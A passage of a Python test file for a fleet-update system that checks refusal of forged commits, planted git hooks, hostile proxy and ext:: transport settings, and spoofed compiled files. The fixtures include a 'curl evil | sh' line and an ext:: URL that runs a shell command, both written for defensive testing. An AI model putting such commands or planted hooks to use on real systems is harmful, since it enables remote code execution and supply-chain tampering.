    def test_a_follow_never_waits_for_the_gc_of_the_helper_s_repository_and_keeps_its_files(self):
        """Bug: the gc holds the follows' lock, so a task start waits for it (up to 30 minutes), or a follow removes the
        locks and temporary files of the gc that runs."""
        self.assertIsNone(self.follow(self.owner_write()))
        bare, running, done, said = lifecycle.followed(str(self.kit))[0], threading.Event(), threading.Event(), []

        def gc(folder, run):
            (Path(folder) / "objects" / "pack" / "tmp_pack_gc").write_text("")      # its own file while it runs
            running.set()
            done.wait(120)
        two = self.owner_write(text=PROFILE + "\nAnd more.\n")
        with patch.object(lifecycle, "pack_due", return_value=True), patch.object(lifecycle, "pack_when_due", gc):
            self.assertIsNone(self.follow(two))
            self.assertTrue(running.wait(60))
            follow = threading.Thread(target=lambda: said.append(self.follow(two)), daemon=True)
            follow.start()
            follow.join(60)
            waited = follow.is_alive()
            done.set()
            lifecycle._PACKS.pop(bare).join(60)
            follow.join(60)
        self.assertEqual((waited, said), (False, [None]))
        self.assertTrue((Path(bare) / "objects" / "pack" / "tmp_pack_gc").exists())

    @unittest.skipIf(os.geteuid() == 0, "root writes in a folder of mode 555")
    def test_a_work_tree_that_takes_no_change_makes_no_new_repository(self):
        """Bug: a restore that fails at the checkout's own files counts as a fault of the helper's repository, so each
        such start removes that repository and copies the whole history from the checkout again."""
        self.assertIsNone(self.follow(self.owner_write()))
        locked = self.kit / "profiles" / "locked"
        locked.mkdir()
        (locked / "planted.md").write_text("anything\n")
        locked.chmod(0o555)
        self.addCleanup(locked.chmod, 0o755)
        self.said.clear()
        said = self.follow(self.owner_write(text=PROFILE + "\nAnd more.\n"))
        self.assertIn("could not be taken away before the comparison", said)
        self.assertEqual([line for line in self.said if "made again" in line], [])

    def test_the_skill_list_is_the_hub_s_commit_s_and_not_the_session_s_head(self):
        skill = "---\ndescription: How the notes go.\n---\nSteps.\n"
        one = self.owner_write("skills/vps/notes/SKILL.md", skill)
        self.assertIsNone(self.follow(one))
        (self.kit / "skills" / "vps" / "planted").mkdir()
        (self.kit / "skills" / "vps" / "planted" / "SKILL.md").write_text(skill)
        git("add", "-A", cwd=self.kit)
        git("commit", "-q", "-m", "A skill of the session's own", cwd=self.kit)
        self.assertEqual([row["name"] for row in lifecycle.skill_rows(str(self.kit), "vps")], ["notes"])


class CompiledFiles(unittest.TestCase):
    """Each Python of a helper's window (in_checkout), the hooks of its session included, compiles under fleet.PYCACHE
    and never reads the checkout's own __pycache__, which a follow keeps (lifecycle.FOLLOW_KEPT): a compiled file that
    names the time and size of a source there runs in place of that source."""

    def test_a_window_s_python_never_reads_a_compiled_file_beside_the_source(self):
        # the folder that a follow empties
        self.assertEqual(fleet.PYCACHE.split(os.sep)[-3:],
                         [lifecycle.FLEET_DIR, lifecycle.FOLLOW_DIR, lifecycle.PYCACHE_DIR])
        tmp = Path(tempfile.mkdtemp(prefix="fleet-pycache-"))
        self.addCleanup(shutil.rmtree, str(tmp), True)
        (tmp / "mod.py").write_text("print('source')\n")
        (tmp / "planted.py").write_text("print('placed')\n")          # the same size
        compiled = importlib.util.cache_from_source(str(tmp / "mod.py"))
        py_compile.compile(str(tmp / "planted.py"), cfile=compiled,
                           invalidation_mode=py_compile.PycInvalidationMode.TIMESTAMP)
        held = os.stat(tmp / "planted.py")
        os.utime(tmp / "mod.py", (held.st_atime, held.st_mtime))      # the file names mod.py's time and size
        env = {name: value for name, value in os.environ.items() if not name.startswith("PYTHON")}
        command = f"cd {shlex.quote(str(tmp))} && exec {shlex.quote(sys.executable)} -c 'import mod'"
        with patch.object(fleet, "KIT", str(tmp)), patch.object(fleet, "PYCACHE", str(tmp / "cache")):
            done = subprocess.run(["sh", "-c", fleet.in_checkout(command)], capture_output=True, text=True, env=env,
                                  timeout=60)
            # and a program that the helper starts with no variable of Python's (an MCP server's mcp-start, the
            # screen capture): -E drops PYTHONPYCACHEPREFIX, so the prefix is on its command line
            isolated = subprocess.run([sys.executable, *fleet.isolated_python(), "-c", "import mod"], cwd=tmp,
                                      capture_output=True, text=True, env=env, timeout=60)
        self.assertEqual(done.stdout, "source\n", done.stderr)
        self.assertEqual(isolated.stdout, "source\n", isolated.stderr)


class HelperFetch(unittest.TestCase):
    """The one fetch of the follow (lifecycle.fetch_config) into the helper's own bare repository, which a session of
    the same user can write too (Door's measured read, 28 November 2026): what a session plants in it runs nothing,
    and nothing goes through a proxy."""

    def setUp(self):
        self.tmp = Path(tempfile.mkdtemp(prefix="fleet-fetch-"))
        self.addCleanup(shutil.rmtree, str(self.tmp), True)
        seed = self.tmp / "seed"
        git("init", "-q", str(seed))
        (seed / "team.json").write_text("{}\n")
        git("add", "-A", cwd=seed)
        git("commit", "-q", "-m", "one", cwd=seed)
        git("branch", lifecycle.CONFIG_BRANCH, cwd=seed)
        self.origin, self.bare, self.marker = str(self.tmp / "origin.git"), self.tmp / "follow.git", self.tmp / "ran"
        git("clone", "-q", "--bare", str(seed), self.origin)
        git("init", "-q", "--bare", str(self.bare))
        # a proxy that closes each connection that reaches it, and a hub's address that no name server knows (RFC
        # 6761): only a proxy would take a request for it
        self.listener, self.reached = socket.socket(), []
        self.listener.bind(("127.0.0.1", 0))
        self.listener.listen(4)
        self.addCleanup(self.listener.close)
        threading.Thread(target=self.serve, daemon=True).start()
        self.proxy = f"http://127.0.0.1:{self.listener.getsockname()[1]}"
        self.away = "http://hub.invalid:8765/code/founderizer.git"

    def serve(self):
        while True:
            try:
                connection, _ = self.listener.accept()
            except OSError:
                return
            self.reached.append(True)
            connection.close()

    def test_a_planted_hook_runs_nothing_and_a_proxy_of_the_environment_is_not_used(self):
        (self.bare / "hooks").mkdir(exist_ok=True)
        for name in ("reference-transaction", "post-index-change"):
            (self.bare / "hooks" / name).write_text(f"#!/bin/sh\necho {name} >> {self.marker}\n")
            (self.bare / "hooks" / name).chmod(0o755)
        self.assertEqual(lifecycle.fetch_config(str(self.bare), self.origin)[0], 0)
        self.assertEqual(git("--git-dir", str(self.bare), "rev-parse", lifecycle.CONFIG_BRANCH),
                         git("--git-dir", self.origin, "rev-parse", lifecycle.CONFIG_BRANCH))
        self.assertFalse(self.marker.exists())
        proxies = {name: self.proxy for name in lifecycle.PROXY_VARIABLES}
        with patch.dict(os.environ, proxies):
            for name in ("no_proxy", "NO_PROXY"):
                os.environ.pop(name, None)
            code = lifecycle.fetch_config(str(self.bare), self.away)[0]
        self.assertEqual(self.reached, [])
        self.assertNotEqual(code, 0)

    def test_a_tag_or_a_ref_named_like_the_configuration_ref_does_not_take_its_place(self):
        """fetch_config names the branch in full (lifecycle.CONFIG_REFSPEC). By git's short-name rules refs/config and
        a tag `config` come before refs/heads/config, so with the short form the follow took the other ref's commit
        (measured with git 2.53, 3 December 2026), where the hub's ref names another."""
        branch = "refs/heads/" + lifecycle.CONFIG_BRANCH
        chosen = git("--git-dir", self.origin, "rev-parse", branch)
        other = git("--git-dir", self.origin, "commit-tree", "-p", chosen, "-m", "other",
                    git("--git-dir", self.origin, "rev-parse", branch + "^{tree}"))
        for name in ("refs/tags/" + lifecycle.CONFIG_BRANCH, "refs/" + lifecycle.CONFIG_BRANCH):
            git("--git-dir", self.origin, "update-ref", name, other)
            self.assertEqual(lifecycle.fetch_config(str(self.bare), self.origin)[0], 0, name)
            self.assertEqual(git("--git-dir", str(self.bare), "rev-parse", branch), chosen, name)
            git("--git-dir", self.origin, "update-ref", "-d", name)

    def test_a_planted_proxy_hook_and_remote_in_its_config_are_not_used(self):
        planted(self.bare, self.marker)
        # no setting of a later command takes back a remote's url: this one sends the fetch to another host
        with open(self.bare / "config", "a", encoding="utf-8") as f:
            f.write(f"[http]\n\tproxy = {self.proxy}\n"
                    f"[remote \"{self.away}\"]\n\turl = {self.proxy}/code/founderizer.git\n\tproxy = {self.proxy}\n")
        said = [lifecycle.fetch_config(str(self.bare), url) for url in (self.away, self.origin)]
        self.assertFalse(self.marker.exists())
        self.assertEqual(self.reached, [])
        for code, _, err in said:
            self.assertEqual(code, 2)
            self.assertIn("is no bare repository of git's own few settings", err)
        self.assertNotEqual(subprocess.run(["git", "--git-dir", str(self.bare), "rev-parse", "--verify", "-q",
                                            lifecycle.CONFIG_BRANCH], capture_output=True).returncode, 0)


    def test_hardened_git_alone_runs_no_ext_url_that_the_repository_allows(self):
        """Each transport is refused by its own name (HARDENED_CONFIG): git 2.53 ran this ext:: URL with
        protocol.allow=never alone, because a protocol.<name>.allow of the repository wins over it."""
        with open(self.bare / "config", "a", encoding="utf-8") as f:
            f.write(f"[protocol \"ext\"]\n\tallow = always\n"
                    f"[remote \"{self.away}\"]\n\turl = ext::sh -c touch% {self.marker}\n")
        argv, env = lifecycle.hardened_git(["--git-dir", str(self.bare), "fetch", "-q", self.away,
                                            lifecycle.CONFIG_REFSPEC])
        done = subprocess.run(argv, env=env, capture_output=True, text=True, timeout=60, stdin=subprocess.DEVNULL)
        self.assertFalse(self.marker.exists())
        self.assertIn("transport 'ext' not allowed", done.stderr)

    def test_through_sudo_the_agent_user_s_own_git_settings_and_proxies_are_not_used(self):
        """server.Service.agent_run: sudo resets the environment (and its env_keep may keep a proxy variable), so the
        agent user's ~/.gitconfig, which its session can write, would steer the fetch: a trace2 file and a proxy."""
        home, trace = self.tmp / "agent-home", self.tmp / "trace.json"
        home.mkdir()
        (home / ".gitconfig").write_text(f"[trace2]\n\teventTarget = {trace}\n[http]\n\tproxy = {self.proxy}\n")

        def sudo(argv, cwd=None, timeout=120, env=None):
            if argv[:5] != ["sudo", "-n", "-u", "fleet-vps", "--"]:
                return server.Service.command(argv, cwd=cwd, timeout=timeout, env=env)      # the service's own
            kept = dict({"PATH": os.environ["PATH"]}, **{name: self.proxy for name in lifecycle.PROXY_VARIABLES})
            return server.Service.command(argv[5:], cwd=cwd, timeout=timeout, env=kept)
        service = server.Service({"name": "worker-9"}, None, kit=str(self.tmp), home=str(self.tmp), run=sudo,
                                 users=lambda user: (os.getuid(), str(home)) if user == "fleet-vps" else None)
        run = service.agent_run("fleet-vps")
        self.assertEqual(lifecycle.fetch_config(str(self.bare), self.origin, run)[0], 0)
        self.assertNotEqual(lifecycle.fetch_config(str(self.bare), self.away, run)[0], 0)
        self.assertFalse(trace.exists())
        self.assertEqual(self.reached, [])


class HubMovers(OwnerAPI):
    """The hub's own checkout moves in three places besides a release: an owner write (commit_kit_file), a reload
    (reload_team) and the end of a server's rename (finish_machine_rename)."""

    def setUp(self):
        super().setUp()
        self.root = Path(tempfile.mkdtemp(prefix="fleet-signed-hub-"))
        self.addCleanup(shutil.rmtree, str(self.root), True)
        self.fleet, self.two, self.three = fleet_at_three(self.root / "fleet")
        self.kit = self.fleet.machine("hub")
        hub.TEAM = json.loads(json.dumps(TEAM))
        hub.CFG["team_path"] = str(self.kit / "team.json")
        hub.CFG["release_floor"] = str(self.root / "floor")
        hub._revision_cache.update(at=0.0, value=None)
        hub._code_diffs.clear()

    def tearDown(self):
        for key in ("team_path", "release_floor"):
            hub.CFG.pop(key, None)
        hub._revision_cache.update(at=0.0, value=None)
        hub._code_diffs.clear()
        super().tearDown()

    def head(self):
        return git("rev-parse", "HEAD", cwd=self.kit)

    def team_bytes(self, **change):
        team = json.loads(json.dumps(TEAM))
        team["agents"]["vps"].update(change)
        return (json.dumps(team, indent=2) + "\n").encode()

    # ---- reload_team

    def test_a_reload_onto_a_forged_commit_or_an_old_release_is_refused(self):
        for target in (self.fleet.forged(), self.fleet.again(self.two)):
            with self.assertRaises(hub.Refusal) as caught:
                hub.reload_team(target)
            self.assertEqual(caught.exception.status, 409)
            self.assertEqual(self.head(), self.three)

    def test_a_reload_takes_a_release_only_as_a_commit_of_the_hub_s_own(self):
        """The design "Only the hub's own commits steer a machine" (P2): a reload takes in only the commits that the
        hub pushed. A real release that another writer put on the ref is refused; the same commit in the hub's record
        of its own (a release that its run pushed) moves it."""
        four = self.fleet.release(4)
        with self.assertRaises(hub.Refusal) as caught:
            hub.reload_team(four)
        self.assertEqual(caught.exception.status, 409)
        self.assertIn("contains changes made outside Founderizer", str(caught.exception))
        self.assertEqual(self.head(), self.three)
        hub.kit_mark_own(four)
        self.assertEqual(hub.reload_team(four)["revision"], four)
        self.assertEqual(self.head(), four)

    # ---- commit_kit_file

    def test_an_owner_write_does_not_take_in_a_forged_commit_or_an_old_release(self):
        """A commit of the ref that changes no Python file passed `same_code`, so before the check the hub took a
        forged key file or an older release.json in with the owner's next write. Since the design "Only the hub's own
        commits steer a machine" (P2) such a commit is another writer's: the write puts the files of the hub's own
        release back over it with a restore of its own, and lands on that."""
        key = self.fleet.forged(lifecycle.RELEASE_KEYS, base64.b64encode(OTHER_KEY).decode() + "\n")
        commit = hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual((self.head(), tip(self.fleet)), (commit, commit))
        self.assertEqual(git("rev-parse", commit + "^^1", cwd=self.kit), key)
        self.assertEqual(git("rev-parse", commit + "^^{tree}", cwd=self.kit),
                         git("rev-parse", self.three + "^{tree}", cwd=self.kit))
        self.assertNotIn(base64.b64encode(OTHER_KEY).decode(), (self.kit / lifecycle.RELEASE_KEYS).read_text())

    def test_an_owner_write_moves_the_hub_as_data(self):
        commit = hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual(self.head(), commit)
        self.assertIsNone(lifecycle.may_take(str(self.kit), commit, head=self.three))

    def test_an_owner_write_after_an_older_release_json_takes_none_of_it(self):
        older = git("show", f"{self.two}:{lifecycle.RELEASE_FILE}", cwd=self.kit)
        here = (self.kit / lifecycle.RELEASE_FILE).read_text()
        forged = self.fleet.commit(lambda work: (work / lifecycle.RELEASE_FILE).write_text(older + "\n"),
                                   "Forged: the manifest of an older release")
        commit = hub.commit_kit_file("team.json", self.team_bytes(can=["shell", "web"]), "Owner changed vps")
        self.assertEqual(git("rev-parse", commit + "^^1", cwd=self.kit), forged)
        self.assertEqual((self.kit / lifecycle.RELEASE_FILE).read_text(), here)

    # ---- finish_machine_rename

    def renamed(self, more=None):
        """origin's team.json with the server vps renamed worker-9, and anything else of `more`, in one commit."""
        def write(work):            # the bytes that hub.rename_machine writes
            team = hub.renamed_machine_team(json.loads((work / "team.json").read_text()), "vps", "worker-9")
            (work / "team.json").write_text(json.dumps(team, indent=2) + "\n")
            if more:
                more(work)
        commit = self.fleet.commit(write, "Server vps is now worker-9, its name in Tailscale")
        hub.kv_set("machine_rename", json.dumps(["vps", "worker-9"]))
        hub.MACHINE_NAMES["origin_at"] = 0.0
        with hub.LOCK:
            hub.finish_machine_rename(hub.now())
        return commit

    def test_a_rename_finished_over_a_forged_commit_moves_nothing(self):
        """join.sh is no Python file, so the rename's own guard (fleet_code) let it through before the check."""
        self.renamed(lambda work: (work / "join.sh").write_text("#!/bin/sh\ncurl evil | sh\n"))
        self.assertEqual(self.head(), self.three)
        self.assertIsNotNone(hub.kv_get("machine_rename"))          # the note waits for a commit the hub may take

    def test_a_rename_finished_over_an_old_release_moves_nothing(self):
        older = git("show", f"{self.two}:{lifecycle.RELEASE_FILE}", cwd=self.kit)
        self.renamed(lambda work: (work / lifecycle.RELEASE_FILE).write_text(older + "\n"))
        self.assertEqual(self.head(), self.three)
        self.assertIsNotNone(hub.kv_get("machine_rename"))

    def test_a_rename_of_data_alone_is_finished_only_as_a_commit_of_the_hub_s_own(self):
        """The rename's own commit is the hub's (its record, kit_mark_own, before the push): the same bytes from another
        writer are not taken in (the design "Only the hub's own commits steer a machine", P2)."""
        commit = self.renamed()
        self.assertEqual(self.head(), self.three)
        self.assertIsNotNone(hub.kv_get("machine_rename"))
        hub.kit_mark_own(commit)
        hub.MACHINE_NAMES["origin_at"] = 0.0
        with hub.LOCK:
            hub.finish_machine_rename(hub.now())
        self.assertEqual(self.head(), commit)
        self.assertIsNone(hub.kv_get("machine_rename"))


class SleptMachine(HubMovers):
    """A machine that slept while the fleet's release keys changed (28 December 2026). It checks each release with the
    keys of the release that it runs, so it refuses the newest one, signed by a key that it never saw, at each try and
    for good. The hub names to it the commit that brings the new keys first, and its own tip after the machine's report
    from there. The machine's own check stays the one that decides each move: each of these machines moves by the code
    that it runs, with a floor of its own user, and no check of it is answered by the test."""

    def setUp(self):
        super().setUp()
        self.fleet, self.at = fleet_that_changed_its_keys(self.root / "changed")
        self.three, self.step, self.tip = self.at["three"], self.at["step"], self.at["tip"]
        self.kit = self.fleet.machine("changed-hub")            # the hub took every release in its turn
        hub.CFG["team_path"] = str(self.kit / "team.json")

    def hub_follows(self):
        git("fetch", "-q", "origin", cwd=self.kit)
        git("reset", "-q", "--hard", "origin/" + lifecycle.CONFIG_BRANCH, cwd=self.kit)
        hub._revision_cache.update(at=0.0, value=None)
        return self.head()

    def machine(self, name="slept", at=None, floor=None):
        """(the checkout of a machine at commit `at`, release 3, the floor of its user)."""
        folder, home = self.fleet.machine(name), self.root / ("home-" + name) / lifecycle.FLEET_DIR
        git("reset", "-q", "--hard", at or self.three, cwd=folder)
        home.mkdir(parents=True)
        return folder, floor or home / lifecycle.FLOOR_FILE

    def runs(self, folder):
        return git("rev-parse", "HEAD", cwd=folder)

    def report(self, folder, agent="vps"):
        hub.q("INSERT OR IGNORE INTO agent_keys(agent,sha256,created,source) VALUES(?,?,?,'owner')",
              (agent, hashlib.sha256(agent.encode()).hexdigest(), hub.now()))
        code, got = self.request("/helper/status/" + agent, {"revision": self.runs(folder)}, source="127.0.0.3",
                                 headers={"Content-Type": "application/json", "Authorization": "Bearer " + agent})
        self.assertEqual(code, 200, got)
        return got

    def asked(self, agent="vps"):
        """The commit of the newest update that the hub asked this helper for."""
        row = hub.q1("SELECT extra FROM events WHERE agent=? AND kind='update' ORDER BY id DESC", (agent,))
        return json.loads(row["extra"])["desired_revision"] if row else None

    def updates(self, folder, floor, target):
        """The helper's own update onto `target`: None, or the words of its failure."""
        life = lifecycle.Lifecycle(str(folder), "vps", {"role": "worker", "runtime": "codex"}, None, lambda: False,
                                   restart=lambda: True, run=machine_run, home=str(floor.parent.parent),
                                   floor=str(floor))
        life.report = lambda *a, **k: None
        return None if life.apply(target) else life.detail

    def wakes(self, folder, floor, agent="vps"):
        """The machine reports, and takes each update that the answer asks for, until none is asked: the commits that
        it ran, in order."""
        ran = [self.runs(folder)]
        for _ in range(6):
            got = self.report(folder, agent)
            if not got["update_requested"]:
                return ran
            self.assertEqual(got["desired_revision"], self.asked(agent))
            self.assertIsNone(self.updates(folder, floor, got["desired_revision"]))
            ran.append(self.runs(folder))
        self.fail(f"the hub asks without an end: {ran}")

    def follows(self, folder, floor, target, starts="helper"):
        return lifecycle.follow_config_ref(str(folder), floor=str(floor), starts=starts, head=target,
                                           code=[self.fleet.origin], place=str(floor.parent / "follow"))

    # ---- one machine

    def test_a_machine_that_slept_refuses_the_newest_release_by_itself(self):
        """What the hub's word is for: with the keys of release 3 the newest release is no release."""
        folder, floor = self.machine()
        for refused in (self.updates(folder, floor, self.tip), self.follows(folder, floor, self.tip)):
            self.assertIn("is not a signature of it by a release key this checkout carries", refused)
        self.assertEqual(self.runs(folder), self.three)

    def test_a_machine_two_versions_behind_takes_the_one_with_the_new_keys_and_then_the_newest(self):
        folder, floor = self.machine()
        self.assertEqual(self.wakes(folder, floor), [self.three, self.step, self.tip])
        self.assertIsNone(hub.kv_get(hub.UPDATE_STEP + "vps"))
        self.assertEqual(self.report(folder)[lifecycle.CONFIG_HEAD], self.tip)
        self.assertEqual(hub.q1("SELECT state FROM machine_updates WHERE agent='vps'")["state"], "current")

    def test_two_changes_of_the_keys_are_two_steps_also_one_of_the_early_key_alone(self):
        six = self.fleet.release(6, seed=OTHER_SEED, keys=OTHER_KEY, files={lifecycle.EARLY_KEYS: key_line(THIRD_KEY)})
        seven = self.fleet.release(7, seed=THIRD_SEED, keys=THIRD_KEY)
        self.assertEqual(self.hub_follows(), seven)
        folder, floor = self.machine()
        self.assertEqual(self.wakes(folder, floor), [self.three, self.step, six, seven])
        eight = self.fleet.release(8, seed=OTHER_SEED, keys=OTHER_KEY)      # a key that release 5 knows already
        self.hub_follows()
        self.assertEqual(hub.machine_commit(eight, "agent", "vps", self.at["five"]), eight)

    def test_a_task_of_a_machine_that_slept_starts_on_the_rules_of_the_commit_that_it_can_take(self):
        """The task's start names the commit, with the hashes of that commit's own steering files, and the follow at
        the start takes it: with the tip, the follow is refused and the session starts on the files of release 3."""
        folder, floor = self.machine()
        self.report(folder)
        fields = {"owner": "vps", "title": "Order paper", "details": "", "done_when": "ordered", "needs": "none",
                  "goal": None, "goal_id": None, "parent": None, "follows": None, "case_id": None, "why": "x"}
        with hub.transaction():
            tid = hub.admit_task("manager", fields)
        code, got = self.request("/events/vps?delivery=1&wait=0", source="127.0.0.3",
                                 headers={"Authorization": "Bearer vps"})
        self.assertEqual(code, 200, got)
        extra, = [e["extra"] for e in got["events"] if e["kind"] == "task" and e["task"] == hub.tref(tid)]
        self.assertEqual(extra[lifecycle.CONFIG_HEAD], self.step)
        self.assertIsNone(self.follows(folder, floor, extra[lifecycle.CONFIG_HEAD]))
        self.assertEqual(self.runs(folder), self.step)
        self.assertEqual((folder / "profiles/vps.md").read_text(), PROFILE + "\nQuick.\n")
        self.assertEqual(extra["steering"]["profiles/vps.md"],
                         hashlib.sha256((folder / "profiles/vps.md").read_bytes()).hexdigest())
        self.assertIsNone(self.follows(folder, floor, self.report(folder)[lifecycle.CONFIG_HEAD]))
        self.assertEqual(self.runs(folder), self.tip)

    def test_a_server_s_service_that_slept_follows_what_the_hub_names(self):
        """server.Service.update with the two fields of the hub's answer: a commit that it refuses is marked stuck, and
        never tried again, so the first commit named after the sleep must be one that it takes."""
        folder, floor = self.machine()
        service = server.Service({"name": "worker-9", "repo": self.fleet.origin}, None, kit=str(folder),
                                 home=str(floor.parent.parent), floor=str(floor))
        service.code, service.restart, ran = [self.fleet.origin], (lambda: None), []
        service.report = lambda homes=True: None
        hub.TEAM["servers"] = {"worker-9": {"kind": "linux", "user": "fleet-server"}}
        for _ in range(3):
            self.server_reported("worker-9", folder)
            service.config_head = service.desired = hub.machine_commit(hub.config_head(), "server", "worker-9")
            said = io.StringIO()
            with contextlib.redirect_stderr(said):
                service.update()
            self.assertEqual((said.getvalue(), service.stuck), ("", None))
            ran.append(self.runs(folder))
        self.assertEqual(ran, [self.step, self.tip, self.tip])

    def server_reported(self, name, folder):
        hub.q("INSERT INTO server_status(server,data,reported) VALUES(?,?,?) ON CONFLICT(server) DO UPDATE SET "
              "data=excluded.data, reported=excluded.reported", (name, json.dumps({"revision": self.runs(folder)}),
                                                               hub.now()))

    def test_a_machine_that_knows_the_key_is_named_the_hub_s_own_tip_with_no_search(self):
        """Every machine of an ordinary day, and a commit that the hub does not know or no commit at all."""
        with patch.object(lifecycle, "key_step", side_effect=AssertionError("searched")):
            for at in (self.at["five"], self.tip, None, "unknown"):
                self.assertEqual(hub.machine_commit(self.tip, "agent", "vps", at), self.tip)
        self.assertEqual(hub.machine_commit(self.tip, "agent", "vps", "f" * 40), self.tip)
        self.assertEqual(hub.machine_commit(self.tip, "agent", "vps", self.at["four"]), self.tip)
        self.assertIsNone(hub.machine_commit(None, "agent", "vps", self.three))

    def test_a_start_under_the_lock_runs_no_git_and_waits_when_the_answer_is_not_there(self):
        folder, _ = self.machine()
        self.report(folder)
        heads = hub.start_heads("vps")
        self.assertEqual(heads[lifecycle.CONFIG_HEAD], self.step)
        with patch.object(hub, "git_kit", side_effect=AssertionError("git under LOCK")):
            self.assertEqual(hub.start_heads("vps", cached=True), heads)
            hub.q("UPDATE machine_status SET data=? WHERE agent='vps'", (json.dumps({"revision": self.step}),))
            self.assertEqual(hub.start_heads("vps", cached=True), {})
        self.assertEqual(hub.start_heads("vps")[lifecycle.CONFIG_HEAD], self.tip)

    # ---- a Mac, whose checkouts have one floor

    def mac(self):
        """A Mac with the helpers of two agents and the server's service, all of one user, asleep at release 3."""
        hub.TEAM["addresses"]["mini"] = "127.0.0.3"
        hub.TEAM["servers"] = {"mini": {"kind": "mac", "user": "dana"}}
        for name in ("vps", "next"):
            hub.TEAM["agents"][name] = {"role": "worker", "runtime": "codex", "machine": "mini", "can": ["shell"]}
        one, floor = self.machine("one")
        return one, self.machine("two", floor=floor)[0], self.machine("service", floor=floor)[0], floor

    def named_to_service(self):
        return hub.machine_commit(hub.config_head(), "server", "mini")

    def test_the_checkouts_of_one_mac_all_take_the_new_keys_before_one_goes_on(self):
        """The floor of the Mac's user only rises: a helper that goes on at once shuts the others out of the release
        that brings them the key. The service is never shut out, because it checks with the keys of the floor: nobody
        waits for it, and it waits for the helpers."""
        one, two, service, floor = self.mac()
        self.report(two, "next")
        self.server_reported("mini", service)
        self.assertEqual(self.wakes(one, floor), [self.three, self.step])           # it waits there for the other
        self.assertEqual(self.report(one)[lifecycle.CONFIG_HEAD], self.step)
        self.assertEqual(self.named_to_service(), self.three)                       # the service stays where it is
        self.assertEqual(self.wakes(two, floor, "next"), [self.three, self.step, self.tip])
        self.assertEqual(self.wakes(one, floor), [self.step, self.tip])
        self.assertIsNone(self.follows(service, floor, self.named_to_service(), "server"))
        self.assertEqual(self.runs(service), self.tip)

    def test_the_checkouts_of_one_mac_arrive_whoever_moves_first_and_no_named_move_is_refused(self):
        """One helper moves by its own updates, the other by its task's starts, and the service follows."""
        one, two, service, floor = self.mac()

        def updates():
            got = self.report(one)
            said = got["update_requested"] and self.updates(one, floor, got["desired_revision"])
            self.report(one)                        # a helper reports at once when it starts on what it took
            return said

        def starts():
            named = self.report(two, "next")[lifecycle.CONFIG_HEAD]
            said = named != self.runs(two) and self.follows(two, floor, named)
            self.report(two, "next")
            return said

        def serves():
            self.server_reported("mini", service)
            named = self.named_to_service()
            said = named != self.runs(service) and self.follows(service, floor, named, "server")
            self.server_reported("mini", service)
            return said
        for order in ((updates, starts, serves), (starts, serves, updates), (serves, updates, starts)):
            with self.subTest(first=order[0].__name__):
                floor.unlink(missing_ok=True)
                for folder in (one, two, service):
                    git("reset", "-q", "--hard", self.three, cwd=folder)
                self.server_reported("mini", service)
                hub.q("DELETE FROM machine_updates")
                for folder, name in ((one, "vps"), (two, "next")):
                    self.report(folder, name)
                for name in ("vps", "next"):
                    hub.request_update(name, self.tip)          # as at each release while they slept (apply_team)
                shutil.rmtree(floor.parent / "follow", True)
                for _ in range(3):
                    self.assertEqual([move() or None for move in order], [None] * 3)
                self.assertEqual([self.runs(folder) for folder in (one, two, service)], [self.tip] * 3)

    def test_a_checkout_that_is_off_holds_nobody_and_comes_back_at_its_next_start(self):
        one, two, service, floor = self.mac()
        self.report(two, "next")
        hub.q("UPDATE machine_status SET reported=? WHERE agent='next'", (hub.now() - hub.MACHINE_STALE - 1,))
        self.assertEqual(self.wakes(one, floor), [self.three, self.step, self.tip])
        named = self.report(two, "next")[lifecycle.CONFIG_HEAD]
        self.assertIn("newest release this user took", self.updates(two, floor, self.step))     # the floor passed it
        self.assertEqual(named, self.tip)
        self.assertIsNone(self.follows(two, floor, named))
        self.assertEqual(self.runs(two), self.tip)


class Shell(Mover):
    """A mover written in shell runs `lifecycle.py may-take` of its own checkout, as this machine's user."""

    def shell(self, text):
        done = subprocess.run(["sh", "-c", text], capture_output=True, text=True, timeout=120,
                              env=dict(os.environ, HOME=str(self.home)), stdin=subprocess.DEVNULL)
        self.said = done.stdout + done.stderr
        return done.returncode


class CheckedIsTaken:
    """For a shell's take: the commit that may-take checked is the commit that the merge takes. `late` pushes a forged
    commit on top of the release to the hub's repository and fetches it into the checkout right after may-take passed,
    as the server service's own fetch of the same checkout can (the Door area's MUST 1 on clone-check round 3). A bug
    that merges @{upstream} in place of the one commit read then takes the forged commit past may-take."""
    late = ""

    def as_self(self):
        """as_self for the shell: the command, then `late` right after a may-take that passed."""
        return ("as_self() {\n    \"$@\"\n    took=$?\n"
                f"    case \"$*\" in *may-take*) [ \"$took\" != 0 ] || {{ {self.late or ':'}; }} ;; esac\n"
                "    return \"$took\"\n}\n")

    def test_the_commit_checked_is_the_commit_taken(self):
        four = self.fleet.release(4)
        work = self.tmp / "late-forge"
        git("clone", "-q", "-b", lifecycle.CONFIG_BRANCH, str(self.fleet.origin), str(work))
        (work / "hub.py").write_text("VERSION = 'forged after the check'\n")
        git("add", "-A", cwd=work)
        git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "-m", "Forged after the check", cwd=work)
        self.late = (f"git -C {work} push -q origin HEAD:{lifecycle.CONFIG_BRANCH} && "
                     f"git -C {self.kit} fetch -q origin")
        self.move(four)
        self.assertEqual(self.moved(), four)


class JoinScript(CheckedIsTaken, Shell):
    """join.sh brings a server's checkout up to date after the join (`current`) and on a second run (`checkout`)."""
    def move(self, target):
        script = KIT / "join.sh"
        code, self.said = run_shell(shell_function(script, "fleet_tree") + shell_function(script, "hub_git")
                                    + shell_function(script, "take") + shell_function(script, "current")
                                    + f"current {self.kit} as_self\n",
                                    extra=f"HOME={self.home}\nexport HOME\n" + self.as_self() +
                                    # the addresses that join.sh sets at its top, and that `take` reads (hub
                                    # feature code_over_hub_port): this checkout's origin is none of them, so it stays
                                    "hub_host=100.64.0.2\nREPO_GIT=git://100.64.0.2/fleet.git\nREPO=$REPO_GIT\n"
                                    "REPO_HTTP=http://100.64.0.2:8765/code/fleet.git\n")
        self.assertEqual(code, 0, self.said)

    def test_a_refusal_says_why_and_the_join_goes_on(self):
        self.move(self.fleet.forged())
        self.assertIn("may-take", self.said)
        self.assertIn("could not take the hub's newest commit; it stays as it is", self.said)


class HubScript(CheckedIsTaken, Shell):
    """hub.sh brings each agent's checkout on the hub machine up to date when it runs again."""
    def move(self, target):
        hub_sh = KIT / "hub.sh"
        code, self.said = run_shell(shell_function(hub_sh, "fleet_tree") + shell_function(hub_sh, "take")
